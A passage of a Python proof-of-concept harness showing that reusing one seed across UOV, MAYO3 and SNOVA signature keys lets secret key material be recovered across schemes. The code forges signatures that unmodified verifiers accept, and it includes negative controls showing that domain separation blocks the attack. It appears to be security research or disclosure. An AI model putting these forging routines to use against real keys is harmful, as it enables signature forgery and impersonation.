                ctypes.byref(v), ctypes.byref(o), ctypes.byref(gf),
                ctypes.byref(pk_len), ctypes.byref(O_len), ctypes.byref(sig_len),
            )
            pk_b = (ctypes.c_ubyte * pk_len.value)()
            pks_b = (ctypes.c_ubyte * 16)()
            O_b = (ctypes.c_ubyte * O_len.value)()
            h_lib.uov_keygen_seed((ctypes.c_ubyte * 32).from_buffer_copy(K32), pk_b, pks_b, O_b)
            pk_bytes, pks_bytes, O_bytes = bytes(pk_b), bytes(pks_b), bytes(O_b)
            assert pks_bytes == X32[:16]
            assert O_bytes == X32[16:16 + O_len.value]
            uov_data[pname] = {
                "h": h_lib, "v_lib": v_lib,
                "v": v.value, "o": o.value, "gf": gf.value,
                "pk": pk_bytes, "pk_seed": pks_bytes, "O": O_bytes, "sig_len": sig_len.value,
            }

        def uov_sign_and_open(pname: str, O_rec: bytes, msg: bytes = fresh_msg) -> int:
            d = uov_data[pname]
            sm = (ctypes.c_ubyte * (len(msg) + d["sig_len"] + 16))()
            smlen = ctypes.c_ulonglong(0)
            rc_s = d["h"].uov_forge_from_O(
                (ctypes.c_ubyte * len(d["pk"])).from_buffer_copy(d["pk"]),
                (ctypes.c_ubyte * len(O_rec)).from_buffer_copy(O_rec),
                (ctypes.c_ubyte * len(msg)).from_buffer_copy(msg),
                len(msg), sm, ctypes.byref(smlen),
            )
            if rc_s != 0:
                return -2
            return int(d["v_lib"].uov_unchanged_open(
                (ctypes.c_ubyte * len(d["pk"])).from_buffer_copy(d["pk"]),
                sm, smlen.value,
                (ctypes.c_ubyte * len(msg)).from_buffer_copy(msg), len(msg),
            ))

        # Tightened 2v - m linear completion on all 4 UOV sets + 1-byte flip control
        uov_tight_results = {}
        for pname in ("Is", "Ip", "III", "V"):
            d = uov_data[pname]
            O_rec, tight_b, rk1, rk2 = uov_complete_from_prefix(d["pk"], d["O"], d["v"], d["o"], d["gf"])
            assert O_rec == d["O"] and rk1 == d["o"] and rk2 == d["v"]
            rc_ok = uov_sign_and_open(pname, O_rec)
            assert rc_ok == 0
            # Wrong-byte control (flip 1 byte in prefix -> completion disagrees & open rejects)
            bad_pref = bytearray(d["O"][:tight_b])
            bad_pref[0] ^= 1
            O_bad, _, _, _ = uov_complete_from_prefix(d["pk"], bytes(bad_pref), d["v"], d["o"], d["gf"])
            rc_bad = -1 if not O_bad else uov_sign_and_open(pname, O_bad)
            assert O_bad != d["O"] and rc_bad == -1
            uov_tight_results[pname] = {
                "tight_bytes": tight_b,
                "two_col_bytes": (2 * d["v"]) // (2 if d["gf"] == 16 else 1),
                "full_O_bytes": len(d["O"]),
                "rank_col1": f"{rk1}/{d['o']}",
                "rank_rem": f"{rk2}/{d['v']}",
                "fresh_open_ok": rc_ok == 0,
                "wrong_byte_rejected": rc_bad == -1,
            }

        # 2. Build MAYO3 (helper + separate unmodified verifier)
        mayo_h, mayo_v = build_mayo3_pair(cc, work)
        m3_cpk = (ctypes.c_ubyte * 4096)()
        m3_O = (ctypes.c_ubyte * 540)()
        m3_cpk_len, m3_sig_len = ctypes.c_int(), ctypes.c_int()
        mayo_h.mayo3_keygen_seed(
            (ctypes.c_ubyte * 32).from_buffer_copy(K32),
            m3_cpk, m3_O, ctypes.byref(m3_cpk_len), ctypes.byref(m3_sig_len),
        )
        m3_cpk_bytes = bytes(m3_cpk[:m3_cpk_len.value])
        m3_O_bytes = bytes(m3_O[:540])
        assert m3_cpk_bytes[:16] == X32[:16] and m3_O_bytes == X32[16:556]
        basis_unique = verify_arbitrary_basis_uniqueness_mayo3(m3_O_bytes)
        assert basis_unique

        # MAYO3 O (540 B) -> UOV Is, Ip, III, V (all 4 directly!)
        mayo3_to_uov = {}
        for pname in ("Is", "Ip", "III", "V"):
            d = uov_data[pname]
            O_rec, _, _, _ = uov_complete_from_prefix(d["pk"], m3_O_bytes, d["v"], d["o"], d["gf"])
            assert O_rec == d["O"]
            assert uov_sign_and_open(pname, O_rec) == 0
            mayo3_to_uov[pname] = True

        # UOV Ip O -> MAYO3 reverse transfer (with 1-byte flip control)
        def mayo3_sign_and_open(O_540: bytes) -> int:
            sm = (ctypes.c_ubyte * (m3_sig_len.value + len(fresh_msg) + 16))()
            smlen = ctypes.c_size_t(0)
            rc_s = mayo_h.mayo3_forge_from_O(
                (ctypes.c_ubyte * len(m3_cpk_bytes)).from_buffer_copy(m3_cpk_bytes),
                (ctypes.c_ubyte * 540).from_buffer_copy(O_540),
                (ctypes.c_ubyte * len(fresh_msg)).from_buffer_copy(fresh_msg),
                len(fresh_msg), sm, ctypes.byref(smlen),
            )
            if rc_s != 0:
                return -2
            return int(mayo_v.mayo3_unchanged_open(
                (ctypes.c_ubyte * len(m3_cpk_bytes)).from_buffer_copy(m3_cpk_bytes),
                sm, smlen.value,
                (ctypes.c_ubyte * len(fresh_msg)).from_buffer_copy(fresh_msg), len(fresh_msg),
            ))

        uov_ip_to_mayo3_ok = mayo3_sign_and_open(uov_data["Ip"]["O"][:540]) == 0
        bad_m3 = bytearray(uov_data["Ip"]["O"][:540])
        bad_m3[0] ^= 1
        uov_ip_to_mayo3_bad_rej = mayo3_sign_and_open(bytes(bad_m3)) == -1
        assert uov_ip_to_mayo3_ok and uov_ip_to_mayo3_bad_rej

        # 3. Build SNOVA I_K, I_B, I_S, V_S (attacker helper + separate unmodified verifier)
        snova_data = {}
        indep_pk_seed = bytes((0xE1 + 7 * i) & 0xFF for i in range(16))  # independent SNOVA public seed!
        for sname in ("SNOVA_I_K", "SNOVA_I_B", "SNOVA_I_S", "SNOVA_V_S"):
            sh, sv = build_snova_pair(cc, work, sname)
            v, o, l, pk_len, sig_len = (ctypes.c_int() for _ in range(5))
            sh.snova_meta(ctypes.byref(v), ctypes.byref(o), ctypes.byref(l), ctypes.byref(pk_len), ctypes.byref(sig_len))
            pk_b = (ctypes.c_ubyte * pk_len.value)()
            S_b = (ctypes.c_ubyte * (l.value * l.value * l.value))()
            T12_b = (ctypes.c_ubyte * (o.value * v.value * l.value * l.value))()
            sh.snova_keygen_and_dump(
                (ctypes.c_ubyte * 16).from_buffer_copy(indep_pk_seed),
                (ctypes.c_ubyte * 32).from_buffer_copy(K32),
                pk_b, S_b, T12_b,
            )
            stream_rec, rk_s = snova_invert_T12_to_stream(bytes(T12_b), bytes(S_b), v.value, o.value, l.value)
            L_bytes = (v.value * o.value * l.value) // 2
            assert rk_s == l.value and stream_rec == X32[:L_bytes]
            snova_data[sname] = {
                "h": sh, "v_lib": sv, "v": v.value, "o": o.value, "l": l.value,
                "pk": bytes(pk_b), "S": bytes(S_b), "T12": bytes(T12_b),
                "L": L_bytes, "stream": stream_rec, "sig_len": sig_len.value,
            }

        def snova_sign_and_open(sname: str, T12_bytes: bytes) -> int:
            d = snova_data[sname]
            sm = (ctypes.c_ubyte * (d["sig_len"] + len(fresh_msg) + 16))()
            smlen = ctypes.c_ulonglong(0)
            rc_s = d["h"].snova_forge_from_T12(
                (ctypes.c_ubyte * len(d["pk"])).from_buffer_copy(d["pk"]),
                (ctypes.c_ubyte * len(T12_bytes)).from_buffer_copy(T12_bytes),
                (ctypes.c_ubyte * len(fresh_msg)).from_buffer_copy(fresh_msg),
                len(fresh_msg), sm, ctypes.byref(smlen),
            )
            if rc_s != 0:
                return -2
            return int(d["v_lib"].snova_unchanged_open(
                (ctypes.c_ubyte * len(d["pk"])).from_buffer_copy(d["pk"]),
                sm, smlen.value,
                (ctypes.c_ubyte * len(fresh_msg)).from_buffer_copy(fresh_msg), len(fresh_msg),
            ))

        # 3a. Public-key-only 128-bit leak: UOV Ip-pkc pk[0:16] exposes first 8 full 4x4 blocks of SNOVA I_K T12!
        ik = snova_data["SNOVA_I_K"]
        uov_pks = uov_data["Ip"]["pk_seed"]
        ik_first8_from_pk = snova_build_T12_from_stream(uov_pks + bytes(ik["L"] - 16), ik["S"], ik["v"], ik["o"], ik["l"])
        pk_only_128bit_leak_ok = (ik_first8_from_pk[:8 * 16] == ik["T12"][:8 * 16])
        assert pk_only_128bit_leak_ok

        # 3b. SNOVA I_K (174 B -> 158 B UOV O) -> UOV Ip -> UOV V cascade
        O_ip_from_ik, _, _, _ = uov_complete_from_prefix(uov_data["Ip"]["pk"], ik["stream"][16:], 74, 45, 256)
        assert O_ip_from_ik == uov_data["Ip"]["O"] and uov_sign_and_open("Ip", O_ip_from_ik) == 0
        O_v_from_ip, _, _, _ = uov_complete_from_prefix(uov_data["V"]["pk"], O_ip_from_ik, 163, 96, 256)
        assert O_v_from_ip == uov_data["V"]["O"] and uov_sign_and_open("V", O_v_from_ip) == 0

        # 3c. Tightened direct single-hop transfers without intermediate Ip:
        #     SNOVA I_B (216 B -> 200 B O) -> UOV III (170 B threshold)
        #     SNOVA I_S (270 B -> 254 B O) -> UOV V (230 B threshold)
        O_iii_from_ib, _, _, _ = uov_complete_from_prefix(uov_data["III"]["pk"], snova_data["SNOVA_I_B"]["stream"][16:], 121, 72, 256)
        assert O_iii_from_ib == uov_data["III"]["O"] and uov_sign_and_open("III", O_iii_from_ib) == 0
        O_v_from_is, _, _, _ = uov_complete_from_prefix(uov_data["V"]["pk"], snova_data["SNOVA_I_S"]["stream"][16:], 163, 96, 256)
        assert O_v_from_is == uov_data["V"]["O"] and uov_sign_and_open("V", O_v_from_is) == 0

        # 3d. Three-scheme cascade: MAYO3 (556 B < 600 B) -> UOV Ip (extends X to 3,346 B) -> SNOVA V_S (600 B)
        O_ip_from_m3, _, _, _ = uov_complete_from_prefix(uov_data["Ip"]["pk"], m3_O_bytes, 74, 45, 256)
        ext_stream = m3_cpk_bytes[:16] + O_ip_from_m3  # 3,346 B >= 600 B
        vs = snova_data["SNOVA_V_S"]
        T12_vs_rec = snova_build_T12_from_stream(ext_stream, vs["S"], vs["v"], vs["o"], vs["l"])
        assert T12_vs_rec == vs["T12"]
        cascade_vs_ok = snova_sign_and_open("SNOVA_V_S", T12_vs_rec) == 0
        bad_stream = bytearray(ext_stream[:600])
        bad_stream[5] ^= 1
        T12_vs_bad = snova_build_T12_from_stream(bytes(bad_stream), vs["S"], vs["v"], vs["o"], vs["l"])
        cascade_vs_bad_rej = snova_sign_and_open("SNOVA_V_S", T12_vs_bad) == -1
        assert cascade_vs_ok and cascade_vs_bad_rej

        # 3e. UOV Ip-pkc -> SNOVA I_K with independent SNOVA pk_seed
        T12_ik_from_uov = snova_build_T12_from_stream(uov_data["Ip"]["pk_seed"] + uov_data["Ip"]["O"], ik["S"], ik["v"], ik["o"], ik["l"])
        assert T12_ik_from_uov == ik["T12"]
        uov_to_ik_ok = snova_sign_and_open("SNOVA_I_K", T12_ik_from_uov) == 0
        assert uov_to_ik_ok

        # 4. Negative controls: QR-UOV (unmodified qrop.c) + FIPS 204-style domain separation
        qruov_bin = build_qruov_probe(cc, work)
        qruov_pks = bytes.fromhex(subprocess.check_output([str(qruov_bin)], text=True).strip())
        assert qruov_pks == hashlib.shake_256(K32 + b"\x00\x01").digest(16)
        qruov_neg_ok = (qruov_pks != X32[:16])
        assert qruov_neg_ok

        # FIPS 204-style domain separation (appending scheme + parameter tag alongside K)
        sep_ip = hashlib.shake_256(K32 + b"UOV-Ip").digest(16 + 3330)
        sep_m3 = hashlib.shake_256(K32 + b"MAYO-3").digest(16 + 540)
        sep_ik = hashlib.shake_256(K32 + b"SNOVA-I_K").digest(174)
        sep_disjoint = (sep_ip[:16] != sep_m3[:16] and sep_ip[:16] != sep_ik[:16] and sep_m3[:16] != sep_ik[:16])
        O_sep_bad, _, _, _ = uov_complete_from_prefix(uov_data["Ip"]["pk"], sep_m3[16:], 74, 45, 256)
        sep_transfer_rejected = (not O_sep_bad) or (uov_sign_and_open("Ip", O_sep_bad) == -1)
        assert sep_disjoint and sep_transfer_rejected

    summary = {
        "candidate": CANDIDATE,
        "status": "PASS",
        "elapsed_seconds": round(time.monotonic() - t0, 2),
        "sources": src_check,
        "within_uov_tight_2v_minus_m": uov_tight_results,
        "mayo3_basis_uniqueness": basis_unique,
        "mayo3_to_uov_all4": mayo3_to_uov,
        "uov_ip_to_mayo3_ok": uov_ip_to_mayo3_ok,
        "uov_ip_to_mayo3_bad_rejected": uov_ip_to_mayo3_bad_rej,
        "pk_only_128bit_snova_ik_leak": pk_only_128bit_leak_ok,
        "snova_ik_to_uov_ip_to_v": True,
        "snova_ib_direct_to_uov_iii": True,
        "snova_is_direct_to_uov_v": True,
        "three_scheme_mayo3_uov_ip_snova_vs_ok": cascade_vs_ok,
        "three_scheme_bad_byte_rejected": cascade_vs_bad_rej,
        "uov_ip_pkc_to_snova_ik_indep_pkseed": uov_to_ik_ok,
        "qruov_be16_negative_control": qruov_neg_ok,
        "fips204_style_domain_sep_control": sep_disjoint and sep_transfer_rejected,
    }
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(summary, indent=2) + "\n")
    if args.json:
        print(json.dumps(summary, indent=2))
    else:
        print(
            f"PASS {CANDIDATE}: 60/60 UOV ov_keypair.c pinned, "
            f"within-UOV 2v-m=4/4 (64/103/170/230 B), pk_only_128b_leak=True, "
            f"cross-scheme MAYO3<->UOV<->SNOVA=OK, qruov_ctrl=True, domain_sep_ctrl=True "
            f"({summary['elapsed_seconds']}s)"
        )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
